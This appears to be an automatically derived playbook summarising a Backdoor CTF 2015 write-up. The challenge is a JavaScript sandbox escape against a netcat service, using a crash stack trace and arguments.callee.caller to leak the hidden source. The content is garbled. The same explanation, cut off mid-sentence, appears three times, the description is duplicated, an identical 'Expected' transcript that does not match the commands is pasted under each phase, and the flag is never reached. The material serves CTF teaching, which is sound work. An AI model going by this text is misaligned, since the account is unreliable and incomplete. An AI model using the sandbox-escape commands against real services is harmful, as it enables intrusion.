# backdoor CTF 2015: CONCEALED

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A6E349C0170051CB`
> Repository: ctfs/write-ups-2015
> Original path: backdoor-ctf-2015/exploit/concealed/README.md
> Source: https://github.com/ctfs/write-ups-2015/blob/172d7cf5cfc238804e127e299868365bec1c19ee/backdoor-ctf-2015/exploit/concealed/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** Backdoor CTF 2015
**Difficulty:** 

## Description

Category: Exploit Points: 225 Author: Amanpreet Singh Difficulty: TODO Solves: 24 Description: All paths have been concealed. Get the hidden flag: nc hack.bckdr.in 8005. Submit sha-256 of the flag

## Concept

Category: Exploit Points: 225 Author: Amanpreet Singh Difficulty: TODO Solves: 24 Description: All paths have been concealed. Get the hidden flag: nc hack.bckdr.in 8005. Submit sha-256 of the flag

## Objective

Reproduce the documented solution for backdoor CTF 2015: CONCEALED and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Write-up
- Write-up (command 2)
- Write-up (command 3)

## Tools

netcat

## Phases

### analysis: Write-up

by mathiasbynens Let’s connect to the service: The welcome message reveals that the flag is hidden in the source code running the service. Some initial testing reveals it’s a JavaScript sandbox: It’s possible to crash the application, which reveals a small part of the source code, but not the flag: In JavaScript function contexts, arguments.callee refers to the currently executing function. As a result, arguments.callee.caller refers to the function that called the current one (i.e. one level up

```bash
nc hack.bckdr.in 8005
######################################
####           CONCEAL            ####
######################################

Welcome to CONCEAL
You have access to object named sandboxed and its functions
Rest everything is sandboxed, don’t be a jerk and break something
Wrap your code in a function and return what you want as output
Flag is hidden somewhere in the code.
Get the flag :D!

home@jail:$
```

**Expected:** home@jail:$ sandboxed
TypeError: Property 'sandboxed' of object # is not a function

home@jail:$ function() { return sandboxed; }
[object Object]

home@jail:$ function() { return Object.keys(sandboxed); }
readFlag,print

home@jail:$ sandboxed.readFlag
flag: wrong_flag

home@jail:$ function() { return sandboxed.readFlag; }
function () {
  text = 'flag: wrong_flag';
  return text;
}

home@jail:$ sandboxed.print
undefined

undefined

home@jail:$ function() { return sandboxed.print; }
function (data) {
  sys.print(data + '\n' + '\n');
}

### analysis: Write-up (command 2)

by mathiasbynens Let’s connect to the service: The welcome message reveals that the flag is hidden in the source code running the service. Some initial testing reveals it’s a JavaScript sandbox: It’s possible to crash the application, which reveals a small part of the source code, but not the flag: In JavaScript function contexts, arguments.callee refers to the currently executing function. As a result, arguments.callee.caller refers to the function that called the current one (i.e. one level up

Documented artifact:
home@jail:$ function() { return this; }

/index.js:76
                sys.print(data + '\n');
                               ^
TypeError: Cannot convert object to primitive value
    at /index.js:76:20
    at /node_modules/prompt/lib/prompt.js:316:32
    at /node_modules/prompt/node_modules/utile/node_modules/async/lib/async.js:142:25
    at assembler (/node_modules/prompt/lib/prompt.js:313:9)
    at /node_modules/prompt/lib/prompt.js:322:32
    at /node_modules/prompt/lib/prompt.js:599:5
    at Interface.onLine (/node_modules/prompt/node_modules/read/lib/read.js:111:5)
    at Interface.emit (events.js:95:17)
    at Interface._onLine (readline.js:203:10)
    at Interface. (readline.js:323:12)

**Expected:** home@jail:$ sandboxed
TypeError: Property 'sandboxed' of object # is not a function

home@jail:$ function() { return sandboxed; }
[object Object]

home@jail:$ function() { return Object.keys(sandboxed); }
readFlag,print

home@jail:$ sandboxed.readFlag
flag: wrong_flag

home@jail:$ function() { return sandboxed.readFlag; }
function () {
  text = 'flag: wrong_flag';
  return text;
}

home@jail:$ sandboxed.print
undefined

undefined

home@jail:$ function() { return sandboxed.print; }
function (data) {
  sys.print(data + '\n' + '\n');
}

### analysis: Write-up (command 3)

by mathiasbynens Let’s connect to the service: The welcome message reveals that the flag is hidden in the source code running the service. Some initial testing reveals it’s a JavaScript sandbox: It’s possible to crash the application, which reveals a small part of the source code, but not the flag: In JavaScript function contexts, arguments.callee refers to the currently executing function. As a result, arguments.callee.caller refers to the function that called the current one (i.e. one level up

Documented artifact:
home@jail:$ function() { return String(arguments.callee.caller); }
function () {return (function() { return String(arguments.callee.caller); })()}

**Expected:** home@jail:$ sandboxed
TypeError: Property 'sandboxed' of object # is not a function

home@jail:$ function() { return sandboxed; }
[object Object]

home@jail:$ function() { return Object.keys(sandboxed); }
readFlag,print

home@jail:$ sandboxed.readFlag
flag: wrong_flag

home@jail:$ function() { return sandboxed.readFlag; }
function () {
  text = 'flag: wrong_flag';
  return text;
}

home@jail:$ sandboxed.print
undefined

undefined

home@jail:$ function() { return sandboxed.print; }
function (data) {
  sys.print(data + '\n' + '\n');
}

## Source

- Repository: `ctfs/write-ups-2015`
- Path: `backdoor-ctf-2015/exploit/concealed/README.md`
- Commit: `172d7cf5cfc238804e127e299868365bec1c19ee`
- URL: https://github.com/ctfs/write-ups-2015/blob/172d7cf5cfc238804e127e299868365bec1c19ee/backdoor-ctf-2015/exploit/concealed/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
